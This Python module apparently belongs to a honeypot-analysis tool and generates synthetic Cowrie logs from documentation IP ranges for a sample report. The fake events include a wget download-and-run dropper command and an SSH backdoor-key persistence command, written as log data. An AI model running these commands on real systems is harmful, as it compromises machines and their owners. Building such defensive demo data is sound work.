"""Synthetic Cowrie logs for the sample report and demos.

Deterministic (seeded), and built only from documentation address ranges (RFC 5737:
192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24; RFC 3849: 2001:db8::/32), so nothing in
them points at a real machine. The shapes mimic real bot traffic: password guessing, a
download-and-run script, an SSH key planted by one campaign, Telnet probes.
"""

from __future__ import annotations

import base64
import json
import random
import struct
from datetime import UTC, datetime, timedelta

START = datetime(2026, 11, 30, tzinfo=UTC)
PASSWORDS = ["123456", "admin", "root", "password", "12345678", "qwerty", "1234", "ubnt", "pass"]
USERS = ["root", "admin", "ubuntu", "pi", "oracle", "test", "user"]


def _key(seed: int) -> str:
    body = random.Random(seed).randbytes(32)
    blob = struct.pack(">I", 11) + b"ssh-ed25519" + struct.pack(">I", 32) + body
    return base64.b64encode(blob).decode()


def _source(rnd: random.Random) -> str:
    net = rnd.choice(["198.51.100", "203.0.113", "192.0.2"])
    return f"{net}.{rnd.randrange(1, 255)}"


def synthetic_events(sessions: int = 160, days: int = 7, seed: int = 1) -> list[str]:
    """Cowrie JSON lines for `sessions` connections spread over `days` days."""
    rnd = random.Random(seed)
    key = _key(seed)
    lines: list[str] = []
    for n in range(sessions):
        day = rnd.choices(range(days), weights=[3, 5, 2, 0, 2, 4, 3][:days] or None)[0]
        t = START + timedelta(days=day, seconds=rnd.randrange(86_400))
        session, src = f"{seed:04x}{n:08x}", _source(rnd)
        kind = rnd.choices(["guess", "dropper", "keys", "telnet"], weights=[5, 3, 2, 2])[0]
        protocol = "telnet" if kind == "telnet" else "ssh"
        base = {"session": session, "src_ip": src, "sensor": "web-prod-02"}

        def emit(eventid: str, seconds: float, _t=t, _base=base, **fields) -> None:
            stamp = (_t + timedelta(seconds=seconds)).isoformat().replace("+00:00", "Z")
            lines.append(json.dumps({**_base, "eventid": eventid, "timestamp": stamp, **fields}))

        emit(
            "cowrie.session.connect",
            0,
            protocol=protocol,
            src_port=rnd.randrange(1024, 65535),
            dst_port=2222,
        )
        if protocol == "ssh":
            emit(
                "cowrie.client.version",
                0.1,
                version=rnd.choice(["SSH-2.0-Go", "SSH-2.0-libssh2_1.10.0"]),
            )
        clock = 1.0
        for _ in range(rnd.randrange(1, 4)):
            emit(
                "cowrie.login.failed",
                clock,
                username=rnd.choice(USERS),
                password=rnd.choice(PASSWORDS),
            )
            clock += 1
        if kind in ("dropper", "keys"):
            emit("cowrie.login.success", clock, username="root", password=rnd.choice(PASSWORDS))
            emit(
                "cowrie.command.input",
                clock + 1,
                input="uname -a; cat /proc/cpuinfo | grep name | wc -l",
            )
        if kind == "dropper":
            host = f"198.51.100.{rnd.choice([20, 21, 22])}"
            emit(
                "cowrie.command.input",
                clock + 2,
                input=f"cd /tmp; wget http://{host}/x86; chmod +x x86; ./x86",
            )
            emit(
                "cowrie.session.file_download",
                clock + 3,
                url=f"http://{host}/x86",
                shasum="5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8",
            )
        if kind == "keys":
            emit(
                "cowrie.command.input",
                clock + 2,
                input=f'cd ~; chattr -ia .ssh; echo "ssh-ed25519 {key} mdrfckr" >> .ssh/authorized_keys',
            )
        emit("cowrie.session.closed", clock + 5, duration=clock + 5)
    return lines


SAMPLE_PATH = "docs/sample-report.html"


def sample_page() -> str:
    """The sample report page: synthetic logs through the real pipeline."""
    from honeylab.events import parse_lines
    from honeylab.html import render
    from honeylab.report import build_report
    from honeylab.sessions import build_sessions

    sessions = build_sessions(parse_lines(synthetic_events()))
    return render(build_report(sessions), title="Sample report (synthetic data)")


def write_sample(path: str = SAMPLE_PATH) -> None:
    from pathlib import Path

    Path(path).write_text(sample_page(), encoding="utf-8", newline="\n")
